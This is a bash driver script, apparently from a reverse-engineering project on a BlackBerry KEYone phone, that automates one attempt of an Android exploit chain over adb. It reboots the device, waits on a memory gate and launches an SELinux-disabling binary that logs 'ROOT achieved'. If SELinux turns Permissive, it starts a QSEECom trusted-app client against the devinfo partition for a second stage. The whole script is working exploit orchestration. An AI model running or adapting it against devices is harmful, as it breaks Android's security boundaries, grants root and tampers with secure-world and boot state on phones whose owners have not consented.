#!/bin/bash
# One stage-1 attempt: fresh boot -> memory gate -> SELinux exploit.
# On a win, pre-start the QSEECom client (waits for the trigger's SIGUSR1).
cd /home/dev/deeps/keyone-re || exit 1
echo "=== roll start $(date) ==="
timeout 300 adb wait-for-device || { echo PRE_NO_DEVICE; exit 2; }
adb push tools/wait_mem.sh /data/local/tmp/wait_mem.sh >/dev/null || echo PUSH_FAIL
adb shell 'chmod 644 /data/local/tmp/wait_mem.sh'
adb reboot
timeout 300 adb wait-for-device || { echo POST_NO_DEVICE; exit 2; }
timeout 90 adb shell 'for i in $(seq 1 60); do [ "$(getprop sys.boot_completed)" = "1" ] && break; sleep 1; done; getprop sys.boot_completed'
adb shell 'rm -f /data/local/tmp/ghost_written /data/local/tmp/selinux.log /data/local/tmp/client_pid /data/local/tmp/client.log /data/local/tmp/root_go /data/local/tmp/walk1_done /data/local/tmp/.ghostlock_cap /data/local/tmp/.ghostlock_t; cp -f /data/local/tmp/blackberry.mdt /data/local/tmp/blackberry; chmod 644 /data/local/tmp/blackberry /data/local/tmp/blackberry.mdt; sync'
echo "--- gate ---"
timeout 330 adb shell 'sh /data/local/tmp/wait_mem.sh 45000 100' 2>&1 | tail -8
echo "--- stage1 ---"
adb shell 'nohup /data/local/tmp/ghostlock-selinux > /data/local/tmp/selinux.log 2>&1 &'
timeout 95 adb shell 'for i in $(seq 1 60); do [ -f /data/local/tmp/ghost_written ] && break; sleep 1; done; getenforce; cat /data/local/tmp/ghost_written 2>&1' 2>&1 | tail -4
echo "--- stage1 stats ---"
timeout 20 adb shell 'grep -E "o3 U=|pre-drain|after free|requeue|overlay|ROOT achieved" /data/local/tmp/selinux.log 2>/dev/null | tail -14' 2>&1
GE=$(timeout 25 adb shell getenforce 2>/dev/null | tr -d '\r')
echo ">>>> GE=[$GE]"
if [ "$GE" = "Permissive" ]; then
  adb shell 'nohup env LD_LIBRARY_PATH=/vendor/lib64:/system/lib64 /data/local/tmp/qsee3 --wait-signal --all-modes --ta-wait 45 --path /data/local/tmp --name blackberry --start-size 16384 --dev-block /dev/block/bootdevice/by-name/devinfo --cmd 0x203 > /data/local/tmp/client.log 2>&1 &'
  timeout 20 adb shell 'for i in $(seq 1 50); do [ -s /data/local/tmp/client_pid ] && break; sleep 0.2; done; echo -n "client_pid="; cat /data/local/tmp/client_pid 2>&1; echo; echo READY_FOR_STAGE2'
else
  echo NO_WIN
fi
echo "=== roll end $(date) ==="
